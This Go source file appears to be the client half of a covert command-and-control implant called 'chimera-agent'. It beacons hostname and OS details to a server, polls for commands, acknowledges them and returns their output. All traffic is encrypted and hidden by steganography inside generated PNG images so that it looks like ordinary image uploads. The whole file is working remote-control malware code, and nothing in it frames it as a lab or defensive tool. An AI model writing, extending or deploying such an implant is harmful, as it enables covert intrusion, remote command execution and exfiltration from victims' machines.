package client

import (
	"bytes"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"image"
	"image/color"
	"io"
	"log"
	"net/http"
	"os"
	"time"

	agentcrypto "chimera-agent/crypto"
	"chimera-agent/stego"
)

type Config struct {
	ServerURL string
	AgentID   string
	Key       []byte
	KeyPrev   []byte

	BeaconSleep time.Duration
	HTTPClient  *http.Client
	CACert      string
	Cert        string
	KeyFile     string
}

type Client struct {
	cfg     Config
	carrier *image.NRGBA
}

func New(cfg Config) *Client {
	if cfg.HTTPClient == nil {
		transport := &http.Transport{
			Proxy:                 http.ProxyFromEnvironment,
			ForceAttemptHTTP2:     true,
			MaxIdleConns:          100,
			IdleConnTimeout:       90 * time.Second,
			TLSHandshakeTimeout:   10 * time.Second,
			ExpectContinueTimeout: 1 * time.Second,
		}

		if cfg.CACert != "" {
			caCert, err := os.ReadFile(cfg.CACert)
			if err != nil {
				log.Printf("WARNING: Failed to read CA cert: %v", err)
			} else {
				caCertPool := x509.NewCertPool()
				caCertPool.AppendCertsFromPEM(caCert)

				tlsConfig := &tls.Config{
					RootCAs: caCertPool,
				}

				if cfg.Cert != "" && cfg.KeyFile != "" {
					cert, err := tls.LoadX509KeyPair(cfg.Cert, cfg.KeyFile)
					if err != nil {
						log.Printf("WARNING: Failed to load client keypair: %v", err)
					} else {
						tlsConfig.Certificates = []tls.Certificate{cert}
						log.Println("[*] mTLS enabled")
					}
				}

				transport.TLSClientConfig = tlsConfig
			}
		}

		cfg.HTTPClient = &http.Client{
			Timeout:   30 * time.Second,
			Transport: transport,
		}
	}
	c := &Client{cfg: cfg}
	c.carrier = generateCarrier()
	return c
}

type envelope struct {
	Version     int            `json:"v"`
	Type        string         `json:"type"`
	TimestampMs int64          `json:"ts"`
	Nonce       string         `json:"nonce"`
	Payload     map[string]any `json:"payload"`
}

func newEnvelope(msgType string, payload map[string]any) *envelope {
	nonce := make([]byte, 16)
	rand.Read(nonce)
	return &envelope{
		Version:     1,
		Type:        msgType,
		TimestampMs: time.Now().UnixMilli(),
		Nonce:       hex.EncodeToString(nonce),
		Payload:     payload,
	}
}

func (e *envelope) toBytes() []byte {
	data, _ := json.Marshal(e)
	return data
}

func parseTaskEnvelope(data []byte) (*Task, error) {
	var raw map[string]json.RawMessage
	if err := json.Unmarshal(data, &raw); err != nil {
		var task Task
		if err2 := json.Unmarshal(data, &task); err2 != nil {
			return nil, fmt.Errorf("parse task: %w", err2)
		}
		return &task, nil
	}

	if _, hasVersion := raw["v"]; hasVersion {
		var env envelope
		if err := json.Unmarshal(data, &env); err != nil {
			return nil, fmt.Errorf("parse envelope: %w", err)
		}
		payloadBytes, err := json.Marshal(env.Payload)
		if err != nil {
			return nil, fmt.Errorf("marshal payload: %w", err)
		}
		var task Task
		if err := json.Unmarshal(payloadBytes, &task); err != nil {
			return nil, fmt.Errorf("parse task payload: %w", err)
		}
		return &task, nil
	}

	var task Task
	if err := json.Unmarshal(data, &task); err != nil {
		return nil, fmt.Errorf("parse legacy task: %w", err)
	}
	return &task, nil
}

func (c *Client) sendRequest(endpoint string, msgType string, payload map[string]any) ([]byte, error) {
	env := newEnvelope(msgType, payload)

	encrypted, err := agentcrypto.Encrypt(env.toBytes(), c.cfg.Key)
	if err != nil {
		return nil, fmt.Errorf("encrypt: %w", err)
	}

	stegoImg, err := stego.Embed(c.getCarrier(), encrypted)
	if err != nil {
		return nil, fmt.Errorf("embed: %w", err)
	}

	var buf bytes.Buffer
	if err := stego.EncodePNG(&buf, stegoImg); err != nil {
		return nil, fmt.Errorf("encode png: %w", err)
	}

	resp, err := c.cfg.HTTPClient.Post(
		c.cfg.ServerURL+endpoint,
		"image/png",
		&buf,
	)
	if err != nil {
		return nil, fmt.Errorf("request: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode == http.StatusNoContent {
		return nil, nil
	}

	if resp.StatusCode != http.StatusOK {
		body, _ := io.ReadAll(resp.Body)
		return nil, fmt.Errorf("server returned %d: %s", resp.StatusCode, body)
	}
	
	respBody, _ := io.ReadAll(resp.Body)
	if len(respBody) == 0 {
		return nil, nil
	}
	return respBody, nil
}

func (c *Client) Beacon(hostname, osInfo string) error {
	_, err := c.sendRequest("/beacon", "beacon", map[string]any{
		"id":       c.cfg.AgentID,
		"hostname": hostname,
		"os":       osInfo,
	})
	return err
}

type Task struct {
	CmdID   int    `json:"cmd_id"`
	Command string `json:"command"`
}

func (c *Client) FetchTask() (*Task, error) {
	resp, err := c.cfg.HTTPClient.Get(
		c.cfg.ServerURL + "/task/" + c.cfg.AgentID,
	)
	if err != nil {
		return nil, fmt.Errorf("fetch task: %w", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode == http.StatusNoContent {
		return nil, nil
	}
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("fetch task: status %d", resp.StatusCode)
	}

	img, err := stego.DecodePNG(resp.Body)
	if err != nil {
		return nil, fmt.Errorf("fetch task decode png: %w", err)
	}

	encrypted, err := stego.Extract(img)
	if err != nil {
		return nil, fmt.Errorf("fetch task extract: %w", err)
	}

	decrypted, err := agentcrypto.Decrypt(encrypted, c.cfg.Key, c.cfg.KeyPrev)
	if err != nil {
		return nil, fmt.Errorf("fetch task decrypt: %w", err)
	}

	return parseTaskEnvelope(decrypted)
}

func (c *Client) AckTask(cmdID int) error {
	_, err := c.sendRequest(
		"/task/"+c.cfg.AgentID+"/ack", 
		"ack", 
		map[string]any{"cmd_id": cmdID},
	)
	return err
}

func (c *Client) StartTask(cmdID int) error {
	_, err := c.sendRequest(
		"/task/"+c.cfg.AgentID+"/start", 
		"ack",  // Message type 'ack' or 'start'? Protocol says 'ack' in enum but logic might want specific. Using 'ack' generally or 'task' might be confusing. 
		// Wait, usage in server: msg_type=ACK vs START?
		// Server implementation of handle_start doesn't check msg_type strictly, but let's be correct. 
		// In protocol.py: BEACON, TASK, RESULT, ACK. No START.
		// I'll use ACK for now, or add START to protocol.py? 
		// Actually server ignores msg_type usually. I'll use 'ack' for both or 'start' if I added it.
		// I didn't change protocol.py enum. So I'll use 'ack' for start too or just 'ack'.
		map[string]any{"cmd_id": cmdID},
	)
	return err
}

func (c *Client) SendResult(cmdID int, output string) error {
	_, err := c.sendRequest(
		"/result/"+c.cfg.AgentID, 
		"result", 
		map[string]any{
			"cmd_id": cmdID,
			"output": output,
		},
	)
	return err
}

func (c *Client) getCarrier() *image.NRGBA {
	bounds := c.carrier.Bounds()
	cp := image.NewNRGBA(bounds)
	copy(cp.Pix, c.carrier.Pix)
	return cp
}

func generateCarrier() *image.NRGBA {
	const size = 512
	img := image.NewNRGBA(image.Rect(0, 0, size, size))
	for y := 0; y < size; y++ {
		for x := 0; x < size; x++ {
			img.SetNRGBA(x, y, color.NRGBA{
				R: uint8((x + y) % 256),
				G: uint8((x*2 + y) % 256),
				B: uint8((y*2 + x) % 256),
				A: 255,
			})
		}
	}
	return img
}
